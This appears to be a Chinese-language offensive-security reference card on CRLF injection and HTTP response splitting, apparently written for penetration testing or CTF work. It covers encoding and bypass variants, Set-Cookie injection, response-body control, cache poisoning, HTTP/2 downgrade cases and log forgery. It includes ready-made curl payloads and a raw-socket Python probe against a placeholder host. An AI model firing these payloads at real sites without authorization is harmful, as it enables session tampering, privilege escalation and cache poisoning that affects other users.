---
title: CRLF 注入与响应头拆分
categories: ["web"]
topics: ["响应头拆分", "Set-Cookie 注入", "缓存投毒", "HTTP/2 差异", "重定向劫持"]
signals: ["%0d%0a", "CRLF", "Set-Cookie 注入", "响应头拆分", "%E5%98%8A", "header injection"]
load_when: 用户输入被拼进响应头、重定向 Location 或日志字段时
---

# CRLF 注入与响应头拆分

> **适用版本**：任何把用户输入写入 HTTP 头/状态行的实现；PHP<8.1 部分场景、Servlet 容器按版本差异明显
> **最后更新**：2026-12-05
> **覆盖**：`%0d%0a` 与 Unicode 变体、响应头拆分、Set-Cookie 注入、重定向与缓存投毒链、HTTP/2 下差异
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：应用把某个请求参数放进响应头（`Location`、`Set-Cookie`、`Content-Disposition`、自定义头），且参数值在响应里可见。典型入口是登录后的跳转参数、语言/主题切换、文件下载的文件名。

第二信号：日志文件或邮件头里出现用户输入。CRLF 在这里可伪造日志行（绕过日志解析）或注入额外邮件头。

5 分钟命令清单：

```bash
# 1. 观察输入是否原样进入响应头
curl -s -D- -o /dev/null "https://target.example/redirect?next=/home" | grep -i "^location"

# 2. 注入裸 CRLF（curl 会自动编码，需用 --path-as-is 或原始 socket）
curl -s -D- -o /dev/null --path-as-is \
  "https://target.example/redirect?next=/home%0d%0aX-Test:%20injected" | sed -n '1,10p'

# 3. 注入 Set-Cookie（关键验证点：是否真的多出一条 Set-Cookie）
curl -s -D- -o /dev/null --path-as-is \
  "https://target.example/redirect?next=/home%0d%0aSet-Cookie:%20pwn=1" | grep -i "set-cookie"

# 4. 用原始 socket 排除客户端编码干扰
printf 'GET /redirect?next=/home%%0d%%0aX-Test:%%20in HTTP/1.1\r\nHost: target.example\r\nConnection: close\r\n\r\n' \
  | openssl s_client -quiet -connect target.example:443 2>/dev/null | head -20
```

| 现象 | 推断 |
| --- | --- |
| 响应头出现 `X-Test: injected` | 存在头拆分，可直接接 Set-Cookie 或伪造响应体 |
| `%0d%0a` 被剥成 `%0d%0a` 字面量或被删 | 有过滤，尝试编码变体或双重编码 |
| 响应变成两个 HTTP 响应（可见第二个 `HTTP/1.1 200`） | 完整响应拆分，可做缓存投毒/请求走私 |
| 只有 `%0a` 生效 | 服务端只校验 CR，单独 LF 也能拆行（部分实现） |
| HTTP/2 下不生效但 HTTP/1.1 生效 | 见「HTTP/2 下差异」一节，可能需要在 H2 层做特殊处理 |
| `Location` 带 `%0d%0a` 但浏览器不跳转 | 浏览器在解析 Location 时会截断，需从服务端/缓存层面看效果 |

## 核心知识点

### CRLF 的基本形态与编码变体

HTTP/1.1 头以 `CRLF`（`\r\n`，即 `%0d%0a`）分隔。任何能被解码成这两个字节的输入都能拆出新头。常见变体：

| 形态 | 说明 |
| --- | --- |
| `%0d%0a` | 标准 URL 编码，最常用 |
| `%0D%0A` | 大小写变体，绕过只匹配小写的过滤 |
| `%0a%0d` | 顺序颠倒，少数解析器宽容 |
| `%0a` | 单独 LF，部分服务端/代理接受 |
| `\r\n` 直接字节 | 在 raw socket 中直接发送，绕过所有 URL 解码层 |
| 双重编码 `%250d%250a` | 应用先解一次码用于校验，再解一次写入头时生效 |
| Unicode 变体 `%E5%98%8A%E5%98%8D` | UTF-8 的 U+560A/U+560D，在一些做 Unicode→ASCII 归一化的组件里被折叠为 CR/LF |
| `%E5%98%8A` + `%0A` | 混合形态，绕过「必须同时出现 %0d 和 %0a」的规则 |

Unicode 变体的原理：部分老版本 Servlet 容器、日志组件或正则过滤会把 `\u560A` 视为可打印字符放行，而下游的 ISO-8859-1 转换又把它的低字节 `0x0A` 保留下来，最终形成换行。这类行为依赖具体实现，**不要假设一定生效，必须实测**。

### 响应头拆分的三种后果

1. **注入新头**：`%0d%0aX-Forwarded-Host:%20evil.example`。可用于绕过依赖该头的下游路由、污染 CDN 缓存键。
2. **注入 Set-Cookie**：`%0d%0aSet-Cookie:%20admin=1;%20Path=/`。若后端之后读取该 Cookie 做鉴权判断，直接从注入升级为提权（需结合具体的「信任 Cookie 内容」逻辑）。
3. **注入完整响应体**：`%0d%0a%0d%0a<html>...`。头部结束后就是 body，攻击者可让目标域返回任意 HTML，等价于该域上的存储型 XSS。这是危害最高的一种，可直接用于窃取同域 Cookie 或发起同源请求。

判断是哪种后果，取决于后续还有没有写入点：只注入一次时通常只能加头；如果能注入两段（一次拆头 + 一次结束头部），就能控制 body。

### Set-Cookie 注入的细节

响应可以有多个 `Set-Cookie`，浏览器全部接受。因此注入的 Cookie 会与合法 Cookie 并存。要点：

- 路径与域：注入 `Path=/`、`Domain=.target.example` 可让 Cookie 覆盖更大范围。
- `HttpOnly`/`Secure` 属性只影响 JS 可读性与传输，不影响是否被发送。
- 若存在 Cookie 前缀保护（`__Host-`、`__Secure-`），注入的同名 Cookie 会被浏览器丢弃，需要换名字。
- 实际利用价值取决于服务端是否「信任某个本不该由客户端设置的 Cookie」（如 `role=admin`、`debug=1`、缓存键相关的 `X-Forwarded-*` 对应 Cookie）。

### 重定向与开放重定向的联动

`Location` 是 CRLF 注入最常见的位置，因为它天然承载用户输入。组合价值：

- 单纯开放重定向 → 钓鱼。
- 重定向 + CRLF → 在同一次响应里既跳转又注入 Cookie/头。
- 重定向链 + 缓存 → 见下节。

注意浏览器对 `Location` 中的控制字符会做清理，因此「在浏览器里看不到效果」不等于「服务端没注入」；要看的是中间代理/CDN 缓存了什么。

### 缓存投毒链

完整链路：`攻击者构造带 CRLF 的请求 → 中间缓存按 URL 键存储被污染的响应 → 正常用户请求同一 URL 拿到污染响应`。

成立条件：

1. 缓存键不包含被注入的输入（通常只按 path+query 缓存）。
2. 缓存的响应里包含被拆分的头或注入的 body。
3. 缓存不校验响应合法性（多数 CDN 只做基本解析）。

验证方法：先用注入请求命中一次，再用干净请求（不带注入参数）请求同一 URL，观察是否拿到注入内容，并检查 `X-Cache: HIT`、`Age` 等头。

### HTTP/2 下差异

HTTP/2 用二进制帧传头，`\r\n` 在头部值里被 RFC 9113 明确禁止（属 malformed）。实际差异：

- 严格实现（nginx、Envoy 新版本）直接以 `PROTOCOL_ERROR` 重置流，注入在 H2 层无法生效。
- 有些前端把 H2 转成 H1.1 给后端（h2c 降级），若转换器把非法字符原样透传，后端仍会拆分——这是最常见可利用场景。
- 反向情况：攻击者在 H2 里发送合法头，后端 downgrade 到 H1.1 时把某些值（如 `:path` 中的 `%0d%0a`）解码成裸 CRLF，形成「H2 前端看起来安全、后端被污染」。
- 测试结论必须标注入口协议：同一 URL 用 `--http1.1` 与 `--http2` 各测一次。

## 攻击链与解题流程

### Step 1 找可控的头

**目的**：定位所有「输入 → 响应头」的写入点。

**命令**：
```bash
# 对每个参数注入唯一标记，grep 全响应头
for p in next url redirect to lang theme file name callback; do
  curl -s -D- -o /dev/null "https://target.example/?$p=marker12345" \
    | grep -i "marker12345" && echo "^^ param: $p"
done
```

**前提**：能枚举参数名（从页面表单、JS、swagger）。

**失败分支**：没有参数能进头时，改看 body 反射（那是 XSS 不是 CRLF），或检查 `Content-Disposition` 类端点（下载/导出）。

### Step 2 确认编码穿透

**目的**：确认 `%0d%0a` 能活着到达写头的位置。

**命令**：
```bash
for enc in "%0d%0a" "%0D%0A" "%0a" "%250d%250a" "%E5%98%8A%E5%98%8D"; do
  echo "== $enc"
  curl -s -D- -o /dev/null --path-as-is \
    "https://target.example/redirect?next=/a${enc}X-Probe:%20${enc//%/}" \
    | grep -iE "^x-probe|^location" | head -5
done
```

**前提**：目标允许 `--path-as-is` 或能控制原始请求。

**失败分支**：全部被过滤时，尝试把注入点放到 path 段、Cookie 值、或 `Referer` 这类不常被过滤的头。

### Step 3 验证拆分深度

**目的**：判断只能加头，还是能控制 body。

**命令**：
```bash
curl -s -D- --path-as-is \
  "https://target.example/redirect?next=/a%0d%0aX-A:%201%0d%0a%0d%0aPWNED_BODY"
```

**前提**：Step 2 已确认可注入。

**失败分支**：只出现 `X-A: 1` 而无 `PWNED_BODY` → 写头逻辑只允许一个值或过滤了空行；改为拼接两个注入点（若有两处可控）。

### Step 4 组装危害链

**目的**：把「注入一条头」升级为可交付的漏洞。

**命令**：
```bash
# Set-Cookie 注入 PoC
curl -s -D- -o /dev/null --path-as-is \
  "https://target.example/redirect?next=/a%0d%0aSet-Cookie:%20debug=1;%20Path=/;%20Domain=.target.example"
# 然后带该 Cookie 请求受保护接口，看是否行为变化
curl -s -H "Cookie: debug=1" https://target.example/admin | head -5
```

**前提**：目标存在「信任客户端 Cookie 决定权限/行为」的逻辑。

**失败分支**：Cookie 被忽略 → 转向缓存投毒（Step 5），或转向「伪造 `X-Forwarded-Host` 影响密码重置链接」这类头信任链。

### Step 5 缓存投毒验证

**目的**：证明污染可被第三方触发。

**命令**：
```bash
# 1. 投毒
curl -s -D- -o /dev/null --path-as-is \
  "https://target.example/redirect?next=/a%0d%0aX-Poison:%20yes"
# 2. 干净请求同一 URL
curl -s -D- -o /dev/null "https://target.example/redirect?next=/a" | grep -iE "x-poison|x-cache|age"
```

**前提**：目标前面有 CDN/反向代理且缓存键不含注入参数。

**失败分支**：干净请求无污染 → 缓存键包含完整 query，或该响应被标记 `Cache-Control: no-store`；尝试用 path 段做注入点（通常进缓存键）或找「参数被忽略但仍被缓存」的端点。

## 常见变体与绕过

- **双重解码**：`%250d%250a`，应用层解一次校验、框架层再解一次写入。
- **过长的头**：超长输入使服务端缓冲区截断在 `\r` 处，产生「只注入 LF」的部分拆分。
- **头名/头值分离注入**：只在头名位置可控时（如自定义头名），可注入 `:` 改变语义。
- **Cookie 参数注入**：Cookie 值里的 `%0d%0a` 被日志或下游服务写入响应头。
- **`Content-Disposition` 文件名注入**：注入 `%0d%0a%0d%0a` 让下载响应变成 HTML（配合 `Content-Type` 缺失时尤其有效）。
- **邮件头注入**：`To`/`Subject`/`From` 中的 CRLF 可加入 `Bcc:` 实现群发（现代 MTA 多有防护，需实测）。
- **日志注入**：伪造日志行以欺骗日志分析或绕过基于日志的 WAF 规则（把恶意行伪装成正常行）。
- **PHP 特有**：`header()` 在旧版本允许 `\r\n`，新版会抛 `ValueError`；`setcookie()` 早于 7.x 的部分版本存在同类问题。**具体版本行为以实测为准，不要凭记忆断言。**
- **Node.js 特有**：`res.setHeader()` 对非法字符会抛 `ERR_INVALID_CHAR`，但 `res.writeHead(302, {Location: userInput})` 在部分版本只做有限校验——同样需实测。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 说明 |
| --- | --- | --- |
| curl（≥7.60） | 手工探测 | 需要 `--path-as-is` 保留原始路径 |
| python3 | 原始 socket 发送与解析 | 标准库 `socket`/`ssl` 足够 |
| openssl s_client | TLS 下原始请求 | 排除客户端库的编码/校验 |
| Burp Suite Repeater | 逐字节改包 | 观察服务端真实响应 |

### 原始 socket 探测脚本

```python
#!/usr/bin/env python3
"""直接发送含裸 CRLF 的请求，避免客户端库提前编码/拒绝。"""
import socket, ssl, sys

HOST, PORT = sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 443
PAYLOAD = "/redirect?next=/a%0d%0aX-Probe:%20injected%0d%0aSet-Cookie:%20pwn=1"

raw = (
    f"GET {PAYLOAD} HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "User-Agent: crlf-probe\r\n"
    "Connection: close\r\n\r\n"
).encode()

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
with socket.create_connection((HOST, PORT), timeout=10) as s:
    with ctx.wrap_socket(s, server_hostname=HOST) as ss:
        ss.sendall(raw)
        data = b""
        while True:
            chunk = ss.recv(4096)
            if not chunk:
                break
            data += chunk
print(data.decode("latin-1"))
```

### HTTP/1.1 vs HTTP/2 对照测试

```bash
# H1.1 基线
curl -s -D- -o /dev/null --http1.1 --path-as-is \
  "https://target.example/redirect?next=/a%0d%0aX-Probe:%20h1"

# H2 对照（多数 curl 需要 --http2 构建，或改用 nghttp）
curl -s -D- -o /dev/null --http2 --path-as-is \
  "https://target.example/redirect?next=/a%0d%0aX-Probe:%20h2"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| curl 自动重编码导致假阴性 | 响应里出现 `%0d%0a` 字面量而非新头 | 加 `--path-as-is`，或用原始 socket 脚本对照 |
| 只看浏览器表现 | 浏览器没跳转就认为无洞 | 直接看服务端原始响应头，浏览器会清理 Location |
| 把「反射在 body」当 CRLF | body 里有输入但没有新头 | `-D-` 只看头部区，确认新头名是否出现 |
| Unicode 变体假设成立 | 发了 `%E5%98%8A%E5%98%8D` 但无拆分 | 该变体强依赖实现，必须逐个组件实测，不可默认 |
| 缓存投毒未考虑缓存键 | 干净请求拿不到污染 | 对比 `X-Cache`/`Age`，并用相同 query 顺序请求 |
| 忽略 HTTP/2 前端 | H1.1 能注入、H2 不能 | 两个协议各测一遍并记录入口协议 |
| 注入 Set-Cookie 后被同名覆盖 | 关键 Cookie 没生效 | 检查是否被 `__Host-`/`__Secure-` 前缀拦下，或后续 Set-Cookie 覆盖 |
| 忽略响应体控制 | 只有一条头就收工 | 尝试 `%0d%0a%0d%0a` 后接 HTML，验证 body 是否被控制 |

## 进阶方向

- **请求走私联动**：CRLF 在 `Content-Length`/`Transfer-Encoding` 边界上的表现，可与 CL.TE/TE.CL 走私结合。
- **响应拆分与 XSS 的等价性**：控制了 body 就等于控制了该源的 HTML，理解其与存储型 XSS 的差异（一次性、不持久、但可绕 CSP 的 `base-uri` 场景）。
- **SMTP 头注入**：从 Web 表单到邮件服务的完整链路，注意现代 MTA 的 `\r\n` 校验位置。
- **日志注入与检测规避**：伪造日志前缀可欺骗基于正则的告警规则，属防御视角的盲区。
- **代理/框架版本矩阵**：nginx、Envoy、HAProxy、Tomcat、Node 各版本对头内控制字符的处理不同，建立本地矩阵比查文档更可靠。

## 参考来源

1. MDN — HTTP headers 概览 — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers（访问于 2026-12-05）
2. RFC 9112 — HTTP/1.1 Message Syntax（头部字段与 CRLF） — https://www.rfc-editor.org/rfc/rfc9112.html（访问于 2026-12-05）
3. RFC 9113 — HTTP/2（头部字段值禁止 CR/LF） — https://www.rfc-editor.org/rfc/rfc9113.html（访问于 2026-12-05）
4. OWASP — HTTP Response Splitting — https://owasp.org/www-community/attacks/HTTP_Response_Splitting（访问于 2026-12-05）
5. OWASP WSTG — Testing for HTTP Splitting/Smuggling — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling（访问于 2026-12-05）
6. PortSwigger — HTTP response splitting — https://portswigger.net/kb/issues/00200200_http-response-splitting（访问于 2026-12-05）
7. CWE-113 — Improper Neutralization of CRLF Sequences in HTTP Headers — https://cwe.mitre.org/data/definitions/113.html（访问于 2026-12-05）
8. MDN — Set-Cookie — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie（访问于 2026-12-05）
